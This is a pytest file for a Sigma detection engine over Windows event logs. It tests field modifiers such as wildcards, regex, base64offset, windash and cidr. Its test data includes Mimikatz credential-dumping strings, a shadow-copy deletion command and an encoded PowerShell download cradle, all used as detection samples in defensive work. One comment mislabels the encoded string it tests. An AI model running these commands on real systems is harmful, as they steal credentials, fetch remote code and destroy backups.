"""Field conditions and modifiers, checked against the Sigma modifiers appendix."""

from __future__ import annotations

import base64

import pytest

from sigma_evtx.sigma.values import (
    SigmaError,
    UnsupportedFeature,
    base64offset_variants,
    compile_field,
    escape_sigma,
    tokenize_sigma_string,
    windash_variants,
)

from .conftest import make, sysmon


def hit(key, value, event=None, **data):
    event = event or sysmon(1, **data)
    return compile_field(key, value).matches(event)


# --- plain values and wildcards ---------------------------------------------------------
def test_plain_value_is_whole_field_case_insensitive():
    assert hit("Image", "C:\\Windows\\System32\\cmd.exe", Image="c:\\windows\\system32\\CMD.EXE")
    assert not hit("Image", "cmd.exe", Image="C:\\Windows\\System32\\cmd.exe")


def test_wildcards():
    assert hit("Image", "*\\cmd.exe", Image="C:\\Windows\\System32\\cmd.exe")
    # A backslash right before * escapes it, so "path\\anything" needs a doubled backslash.
    assert not hit("Image", "C:\\*\\cmd.exe", Image="C:\\Windows\\System32\\cmd.exe")
    assert hit("Image", "C:\\\\*\\cmd.exe", Image="C:\\Windows\\System32\\cmd.exe")
    assert hit("Image", "prog?.exe", Image="progA.exe")
    assert not hit("Image", "prog?.exe", Image="progAB.exe")
    assert hit("CommandLine", "*a*b*", CommandLine="xxaxxbxx")
    assert not hit("CommandLine", "*b*a*", CommandLine="xxaxxbxx")


def test_backslash_escapes_only_wildcards_and_itself():
    assert tokenize_sigma_string("a\\*b") == ["a", "*", "b"]
    assert tokenize_sigma_string("a*") == ["a", "\0*"]
    assert tokenize_sigma_string("C:\\Windows") == list("C:\\Windows")
    assert tokenize_sigma_string("x\\\\*") == ["x", "\\", "\0*"]
    assert hit("CommandLine", "literal\\*star", CommandLine="literal*star")
    assert not hit("CommandLine", "literal\\*star", CommandLine="literalXstar")
    assert escape_sigma("a*b?c\\") == "a\\*b\\?c\\\\"


def test_list_values_are_or():
    assert hit("Image|endswith", ["\\cmd.exe", "\\powershell.exe"], Image="C:\\x\\powershell.exe")
    assert not hit("Image|endswith", ["\\cmd.exe", "\\pwsh.exe"], Image="C:\\x\\powershell.exe")


def test_numbers_and_booleans():
    event = make(4624, LogonType="3", Elevated="true")
    assert hit("LogonType", 3, event)
    assert not hit("LogonType", 10, event)
    assert hit("Elevated", True, event)
    assert hit("EventID", 4624, event)
    assert hit("GrantedAccess", 4096, sysmon(10, GrantedAccess="0x1000"))  # numeric equality accepts hex


def test_missing_field_does_not_match():
    assert not hit("ParentImage", "*", Image="x")
    assert not hit("ParentImage|contains", "a", Image="x")


def test_null_matches_missing_or_empty():
    assert hit("ParentImage", None, Image="x")
    assert hit("ParentImage", None, ParentImage="")
    assert not hit("ParentImage", None, ParentImage="explorer.exe")


def test_empty_string_matches_only_empty_value():
    assert hit("Details", "", Details="")
    assert not hit("Details", "", Details="x")
    assert not hit("Details", "", Image="x")


# --- match type modifiers ---------------------------------------------------------------
@pytest.mark.parametrize(
    ("mod", "value", "field", "expected"),
    [
        ("contains", "mimikatz", "C:\\Tools\\MimiKatz.exe", True),
        ("startswith", "c:\\tools", "C:\\Tools\\x.exe", True),
        ("startswith", "tools", "C:\\Tools\\x.exe", False),
        ("endswith", ".EXE", "C:\\Tools\\x.exe", True),
        ("endswith", "tools", "C:\\Tools\\x.exe", False),
        ("contains", "too*x", "C:\\Tools\\x.exe", True),
    ],
)
def test_match_types(mod, value, field, expected):
    assert hit(f"Image|{mod}", value, Image=field) is expected


def test_cased():
    assert hit("CommandLine|contains|cased", "IEX", CommandLine="foo IEX bar")
    assert not hit("CommandLine|contains|cased", "IEX", CommandLine="foo iex bar")
    assert hit("CommandLine|cased", "a*Z", CommandLine="abcZ")
    assert not hit("CommandLine|cased", "a*Z", CommandLine="abcz")


def test_all_requires_every_value():
    key = "CommandLine|contains|all"
    assert hit(key, ["delete", "shadows"], CommandLine="vssadmin Delete Shadows /all")
    assert not hit(key, ["delete", "shadows"], CommandLine="vssadmin list shadows")


def test_all_across_multi_valued_field():
    event = make(400, channel="Windows PowerShell", Data=["HostName=ConsoleHost", "HostApplication=powershell -nop"])
    assert compile_field("Data|contains|all", ["ConsoleHost", "-nop"]).matches(event)
    assert compile_field("Data|contains", "HostApplication=").matches(event)


def test_conflicting_match_modifiers():
    with pytest.raises(SigmaError):
        compile_field("Image|startswith|endswith", "x")


def test_unknown_modifier_is_unsupported():
    with pytest.raises(UnsupportedFeature):
        compile_field("Image|sounds_like", "x")


# --- regex ------------------------------------------------------------------------------
def test_re_is_case_sensitive_search_by_default():
    assert hit("CommandLine|re", r"-enc\s+[A-Za-z0-9+/=]{20,}", CommandLine="powershell -enc " + "A" * 24)
    assert not hit("CommandLine|re", "IEX", CommandLine="iex foo")


def test_re_sub_modifiers():
    assert hit("CommandLine|re|i", "IEX", CommandLine="iex foo")
    assert hit("ScriptBlockText|re|m", "^second$", ScriptBlockText="first\nsecond\nthird")
    assert not hit("ScriptBlockText|re", "^second$", ScriptBlockText="first\nsecond\nthird")
    assert hit("ScriptBlockText|re|s", "first.second", ScriptBlockText="first\nsecond")


def test_bad_regex_is_unsupported():
    with pytest.raises(UnsupportedFeature):
        compile_field("CommandLine|re", "(unclosed")


# --- encodings --------------------------------------------------------------------------
def test_windash_variants():
    variants = windash_variants("-enc /x")
    assert "-enc /x" in variants and "/enc -x" in variants and "\u2013enc \u2014x" in variants
    assert len(variants) == 25
    assert hit("CommandLine|windash|contains", " -enc ", CommandLine="powershell /enc AAAA")
    assert hit("CommandLine|windash|contains", " -enc ", CommandLine="powershell \u2013enc AAAA")


def test_base64():
    encoded = base64.b64encode(b"http://").decode()
    assert hit("CommandLine|base64", "http://", CommandLine=encoded)
    assert hit("CommandLine|base64|contains", "http://", CommandLine=f"x {encoded} y")


@pytest.mark.parametrize("prefix", ["", "a", "ab", "abc"])
def test_base64offset_finds_value_at_any_alignment(prefix):
    payload = base64.b64encode(f"{prefix}Invoke-Mimikatz -DumpCreds".encode()).decode()
    assert hit("CommandLine|base64offset|contains", "Invoke-Mimikatz", CommandLine=f"powershell -e {payload}")


def test_base64offset_variants_match_reference():
    # The three canonical fragments for "/c " from the pySigma documentation.
    assert base64offset_variants(b"/bin/sh") == ["L2Jpbi9za", "9iaW4vc2", "vYmluL3No"]


@pytest.mark.parametrize("prefix", ["", "x", "xy"])
def test_wide_base64offset_finds_powershell_encoded_command(prefix):
    script = f"{prefix}IEX (New-Object Net.WebClient).DownloadString('http://x')"
    encoded = base64.b64encode(script.encode("utf-16-le")).decode()
    assert hit("CommandLine|wide|base64offset|contains", "DownloadString", CommandLine=f"powershell -enc {encoded}")
    assert not hit("CommandLine|base64offset|contains", "DownloadString", CommandLine=f"powershell -enc {encoded}")


def test_utf16_variants():
    utf16le = "cmd".encode("utf-16-le").decode("latin-1")
    assert hit("Payload|utf16le|contains", "cmd", Payload=f"x{utf16le}y")
    assert hit("Payload|utf16be", "cmd", Payload="cmd".encode("utf-16-be").decode("latin-1"))
    assert hit("Payload|utf16", "cmd", Payload=("\ufeffcmd".encode("utf-16-le")).decode("latin-1"))


# --- other modifiers ----------------------------------------------------------------------
def test_cidr():
    key = "DestinationIp|cidr"
    assert hit(key, "10.0.0.0/8", DestinationIp="10.20.30.40")
    assert not hit(key, "10.0.0.0/8", DestinationIp="11.0.0.1")
    assert hit(key, ["192.168.0.0/16", "fe80::/10"], DestinationIp="fe80::1%12")
    assert hit(key, "192.0.2.0/24", DestinationIp="::ffff:192.0.2.7")
    assert not hit(key, "10.0.0.0/8", DestinationIp="not-an-ip")
    with pytest.raises(SigmaError):
        compile_field(key, "10.0.0.0/33")


@pytest.mark.parametrize(
    ("key", "value", "expected"),
    [
        ("Count|gt", 5, True),
        ("Count|gt", 6, False),
        ("Count|gte", 6, True),
        ("Count|lt", 7, True),
        ("Count|lte", 5, False),
        ("Count|gt", "0x5", True),
    ],
)
def test_numeric_comparisons(key, value, expected):
    assert hit(key, value, Count="6") is expected


def test_numeric_needs_number():
    with pytest.raises(SigmaError):
        compile_field("Count|gt", "many")
    assert not hit("Count|gt", 1, Count="n/a")


def test_exists():
    assert hit("ParentImage|exists", True, ParentImage="")
    assert not hit("ParentImage|exists", True, Image="x")
    assert hit("ParentImage|exists", False, Image="x")
    with pytest.raises(SigmaError):
        compile_field("ParentImage|exists", "yes")


def test_neq():
    assert hit("User|neq", "SYSTEM", User="alice")
    assert not hit("User|neq", ["SYSTEM", "alice"], User="alice")
    assert hit("User|neq", "SYSTEM", Image="x")  # a missing field is "different"


def test_fieldref():
    assert hit("SourceImage|fieldref", "TargetImage", SourceImage="C:\\a.exe", TargetImage="c:\\A.EXE")
    assert not hit("SourceImage|fieldref", "TargetImage", SourceImage="C:\\a.exe", TargetImage="C:\\b.exe")
    assert hit("CommandLine|fieldref|contains", "Image", CommandLine="C:\\a.exe -x", Image="C:\\a.exe")
    assert not hit("CommandLine|fieldref", "Missing", CommandLine="x")


def test_time_part_modifiers():
    event = sysmon(1, UtcTime="2026-03-14 23:15:00.000")
    assert compile_field("UtcTime|hour", 23).matches(event)
    assert compile_field("UtcTime|hour|gte", 20).matches(event)
    assert compile_field("UtcTime|month", 3).matches(event)
    assert not compile_field("UtcTime|minute", 0).matches(event)


def test_expand_placeholders():
    placeholders = {"admins": ["adm_alice", "adm_bob"]}
    cond = compile_field("User|expand", "CORP\\%admins%", placeholders)
    assert cond.matches(sysmon(1, User="CORP\\adm_bob"))
    assert not cond.matches(sysmon(1, User="CORP\\carol"))
    with pytest.raises(UnsupportedFeature, match="%admins%"):
        compile_field("User|expand", "%admins%")


# --- keywords ---------------------------------------------------------------------------
def test_keywords_search_every_value():
    cond = compile_field("", ["mimikatz", "sekurlsa::"])
    assert cond.matches(sysmon(1, CommandLine="x sekurlsa::logonpasswords"))
    assert not cond.matches(sysmon(1, CommandLine="notepad"))


def test_keyword_with_modifiers():
    cond = compile_field("|all", ["foo", "bar"])
    assert cond.matches(sysmon(1, A="xfoox", B="ybar"))
    assert not cond.matches(sysmon(1, A="xfoox"))


def test_field_lookup_ignores_case_and_spaces():
    event = make(
        5007,
        channel="Microsoft-Windows-Windows Defender/Operational",
        **{"New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\x"},
    )
    assert compile_field("NewValue|contains", "\\Exclusions\\").matches(event)
    assert compile_field("newvalue|contains", "\\Exclusions\\").matches(event)
